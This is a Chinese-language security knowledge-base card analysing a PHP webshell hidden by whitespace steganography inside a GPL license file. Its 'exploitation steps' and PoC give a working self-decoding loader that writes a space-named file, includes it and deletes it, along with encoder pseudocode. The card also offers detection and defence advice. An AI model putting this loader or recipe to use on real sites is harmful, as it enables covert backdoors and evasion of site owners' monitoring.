---
id: web-php-webshell-whitespace-steganography-self-decode
title: PHP 空白符隐写隐藏 webshell：分号后近 300KB 制表符/空格按 8 位编码，自解码写空白名文件并 include
type: scenario
domain: web
path: web/php
technique: php-whitespace-steganography-self-decode-webshell
tags:
- php
- webshell
- steganography
- obfuscation
- evasion
- anti-forensics
- malware
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V943
  verified_at: '2026-11-18T02:01:55+08:00'
  notes: 已对照原文与图01-04核对：license.php 注释间隙中的解码器（preg_split 分号取尾段、chr(9)/chr(32) 按8位 bindec 还原）、末尾十六进制大量 09/20、文本编辑器隐形色块、解码后 webshell（ini_set/Anonymizer/glob）均一致；制表符=1/空格=0、gzdecode→str_rot13→base64_decode 顺序正确；300KB 隐藏内容/30KB 正文/10 倍膨胀与原文一致。dedup 仅 related（carrige-return 终端隐藏等），非同链。未验证点：样本未复跑（PoC 已标注为按原文重建，非逐字代码）；原文为恶意样本分析，无受影响版本，未设 versions；frontmatter 无 sources。
url: /docs/web/php/web-php-webshell-whitespace-steganography-self-decode/
draft: false
kb_aliases:
- 空白符隐写
- whitespace steganography
- PHP 空白符混淆
- license.php 隐藏后门
- tab space 二进制编码
- 空格命名 webshell 文件
---

## 一句话结论

攻击者把一段 PHP 解码器塞进 GPL 许可证文本的注释间隙，并把 web shell 的字节流按“制表符=1、空格=0”每 8 个空白字符编码一个字节，追加到文件最后一个分号之后；访问该 PHP 文件时解码器读取自身、还原出 gzip+rot13+base64 包裹的 web shell，写入名为单个空格的文件后 include 执行并删除，常规查看只看到正常的许可证文本。

## 原理

- **容器伪装**：恶意文件（如 `system/license.php`）主体是 GNU GPL v3 全文，放在 PHP 多行注释里，看起来只是许可证页。攻击者还改了许可证最后一句，把句号换成 `;`，使解码器用 `preg_split("/;/", file_get_contents(basename($_SERVER['PHP_SELF'])))` 取最后一段时，恰好拿到分号之后的全部隐藏内容。
- **空白符编码**：每个明文字节展开为 8 个空白字符，制表符 `0x09` 表示 1、空格 `0x20` 表示 0；解码器以 `substr($cache,$i,8)` 取 8 字符，`str_replace` 成 01 串，`bindec` 转十进制后 `chr()` 还原字节，`$i += 7` 步进。每个字节固定 8 字符，编码/解码无需额外长度信息。
- **为什么用 tab/space 而非换行**：之前同团伙的 JS/CSS 样本用 tab/space/换行三种空白编码，会在文件底部产生数万行可疑空行；本样本不使用 `0x0A`，隐形内容在编辑器中只是一个连续块，不增加行数，隐蔽性更好。
- **二段解码**：空白符还原出的字节流仍不是明文，需再经 `gzdecode`、`str_rot13`、`base64_decode` 组合还原真正的 web shell；样本还把结果写入文件名为一个空格 `" "` 的文件（避免在文件列表中被注意），`include` 执行后 `unlink` 删除。
- **可检测的破绽**：文件体积异常膨胀（可见 GPL 文本约 30KB，实际文件含近 300KB 空白符，约 10 倍）；注释外存在可执行 PHP 段落，删掉该段则隐藏 payload 无法使用；空白块在十六进制视图/选中文本时暴露为大量 `09 20`。

## 触发条件

- 攻击者已具备向站点写入/上传 PHP 文件的能力（上传点、任意文件写、被入侵的运维账号等）。
- Web 服务器会解析执行该文件（`.php` 扩展或可解析后缀）。
- 隐藏内容由攻击者自行生成：合法文本容器 + 解码器 + 空白符编码 payload。

## 利用步骤

1. 准备容器文件：复制一份 GPL 等长文本，将最后一处标点改为 `;`，并在注释块之间留出插入解码器的位置。
2. 插入解码器 PHP：读取自身、按分号切出 `$cache`、8 个空白字符还原一字节，再 `gzdecode → str_rot13 → base64_decode`。
3. 生成 payload：把 web shell 源码先 base64、再 rot13、再 gzip，逐字节转 8 位二进制并替换 1→`\t`、0→空格，追加到文件末尾。
4. 访问文件：解码器还原 webshell，写入文件名 `" "` 的文件，`include` 执行后删除；即使解码器之后被清理，已落盘的空白名 webshell 仍可能残留可用（原文提到受感染站点仍能找到这类文件）。
5. 配套上传器：原文同站还发现恶意 uploader，负责生成伪造的 `license.php` 并向 `.htaccess`、`index.php` 注入恶意代码，维持入口。

## PoC

以下解码器按原文截图与文字描述重建（用于理解算法，不是原文逐字代码）：

```php
<?php
// 取文件最后一个分号之后的内容
$cache = end(preg_split('/;/', file_get_contents(basename($_SERVER['PHP_SELF']))));
$out = '';
for ($i = 0; $i < strlen($cache); $i++) {
    $out .= chr(bindec(str_replace([chr(9), chr(32)], ['1', '0'], substr($cache, $i, 8))));
    $i += 7;
}
// 还原 web shell 并执行
$shell = base64_decode(str_rot13(gzdecode($out)));
$tmp = ' ';
file_put_contents($tmp, '<?php ' . $shell);
include $tmp;
unlink($tmp);
```

编码端（生成隐藏段）思路，与解码器严格互逆：

```text
shell_b64 = base64_encode(shell)
rot       = str_rot13(shell_b64)
gz        = gzip_compress(rot)
hidden    = 对 gz 的每个字节展开 8 位，1 -> \t，0 -> 空格，追加到分号之后
```

原文为恶意样本分析，解码器取自样本；编码端为按算法重建的伪代码，未在真实站点复跑。

## 变体与关联

- 同一手法被用于 JS/CSS 恶意代码：tab/space/换行三种空白编码，文件底部出现数万行空行；PHP 样本省略换行以降低可疑度。
- 与 `web-php-webshell-carriage-return-terminal-hide`（`\r` 回车覆盖隐藏）不同：那是利用终端光标行为欺骗显示，本卡是内容层空白符隐写编码，需解码才能还原。
- 算法来源为公开的 PHPwhitespace 混淆代码（2019 年俄语社区 PoC，灵感来自 2011 年 tab/space 编码思路），攻击者直接复制使用。
- 关联其他 webshell 隐藏手法：图片/元数据隐写、注释块藏码、空白名文件。

## 检测与防御

- 文件完整性监控（FIM）：任何 PHP 文件被修改即告警；生产代码目录设为只读、发布走流水线。
- 检测异常特征：PHP 文件体积远大于正文、注释区外存在可执行代码、文件末尾大段 `09/20` 字节（hex 查看）、目录中出现空白或点号命名的文件。
- webshell 扫描与静态分析（如 YARA 规则匹配 `bindec(str_replace(chr(9)` 组合）；发现可疑文件直接替换为已知干净版本并从备份恢复。
- 限制上传目录不可执行 PHP，收敛写入权限。
